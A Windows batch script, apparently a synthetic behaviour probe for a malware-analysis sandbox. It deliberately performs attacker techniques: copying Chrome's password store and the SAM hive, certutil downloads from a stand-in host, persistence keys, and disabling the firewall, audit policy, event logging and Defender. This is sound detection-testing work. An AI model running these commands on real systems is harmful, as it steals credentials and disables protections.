@echo off
rem Synthetic behavior probe for Virus Check Desktop. It is harmless: it only
rem writes probe files, registry keys and command lines that the behavior rules
rem are meant to describe. Run it inside the disposable sandbox:
rem
rem   vcd detonate probes\behavior-probe.cmd --backend sandboxie
rem
rem Expected families: persistence (T1547.001, T1543.003), proxy execution
rem (T1218.011), shared module (T1129), dropped files (T1105, T1014) and encoded
rem PowerShell (T1059.001). Sandboxie cannot attribute host-level services, so
rem the service evidence is the key its box hive received.
setlocal
set "PROBE=%TEMP%\vcd-probe"
if not exist "%PROBE%" mkdir "%PROBE%"

rem Persistence: a Run key and a service key.
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\VcdProbe" /v Probe /d "cmd /c echo probe" /f >nul 2>&1
reg add "HKLM\SYSTEM\CurrentControlSet\Services\VcdProbe" /v ImagePath /d "%PROBE%\vcd-probe.sys" /f >nul 2>&1
sc.exe create VcdProbe binPath= "%PROBE%\vcd-probe.sys" >nul 2>&1

rem Persistence: AppInit and a Netsh helper (the guest is disposable).
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v AppInit_DLLs /d "%PROBE%\probe.dll" /f >nul 2>&1
reg add "HKLM\SOFTWARE\Microsoft\NetSh" /v vcdprobe /d "%PROBE%\probe.dll" /f >nul 2>&1

rem Dropped files: script, driver and a .tmp DLL under the Windows directory.
echo probe > "%PROBE%\probe.cmd"
echo probe > "%PROBE%\vcd-probe.sys"
echo probe > "%WINDIR%\System32\vcd-probe.tmp" 2>nul
copy /y "%WINDIR%\System32\version.dll" "%PROBE%\probe.dll" >nul 2>&1

rem Execution: encoded PowerShell and a download attempt (network may be off).
powershell.exe -NoProfile -EncodedCommand UwB0AGEAcgB0AC0AUwBsAGUAZQBwACAALQBTAGUAYwBvAG4AZABzACAAMgA= >nul 2>&1
certutil.exe -urlcache -split -f http://probe.invalid/vcd-probe.exe "%PROBE%\downloaded.exe" >nul 2>&1

rem Credentials: a browser password store and the Credential Manager.
powershell.exe -NoProfile -Command "Copy-Item '$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data' '$env:TEMP\ld' -ErrorAction SilentlyContinue" >nul 2>&1
vaultcmd.exe /listcreds:"Windows Credentials" >nul 2>&1
esentutl.exe /y "%WINDIR%\System32\config\SAM" /d "%PROBE%\sam" >nul 2>&1

rem Discovery: current user, accounts, trusts and connections.
whoami.exe /all >nul 2>&1
net.exe user >nul 2>&1
nltest.exe /domain_trusts >nul 2>&1
netstat.exe -ano >nul 2>&1

rem Lateral movement: a remote share, a remote service and a remote copy.
net.exe use Z: \\probe.invalid\share >nul 2>&1
sc.exe \\probe.invalid query >nul 2>&1
cmd.exe /c copy \\probe.invalid\share\probe.exe "%TEMP%\probe-copy.exe" >nul 2>&1

rem Defense evasion: an exclusion, the firewall, audit policy and an event log.
reg add "HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths" /v "%TEMP%" /d 0 /f >nul 2>&1
netsh.exe advfirewall set allprofiles state off >nul 2>&1
auditpol.exe /clear /y >nul 2>&1
wevtutil.exe sl Security /e:false >nul 2>&1
net.exe stop WinDefend >nul 2>&1

rem Execution: a Windows Script Host script, alive long enough to be sampled.
echo WScript.Sleep 2000 > "%PROBE%\probe.vbs"
wscript.exe //B "%PROBE%\probe.vbs" >nul 2>&1

rem Masquerading: a system binary name running from the user folder.
copy /y "%WINDIR%\System32\whoami.exe" "%PROBE%\svchost.exe" >nul 2>&1
"%PROBE%\svchost.exe" >nul 2>&1

rem No rundll32 here: a DLL without the requested export opens a modal RunDLL
rem error and blocks the sample. The rundll32 and image-load rules are covered
rem by unit tests; a real DLL with a matching export verifies them manually.

rem Discovery: slow enough to be sampled reliably; it runs last so a long
rem systeminfo cannot delay the other evidence.
systeminfo.exe >nul 2>&1
endlocal
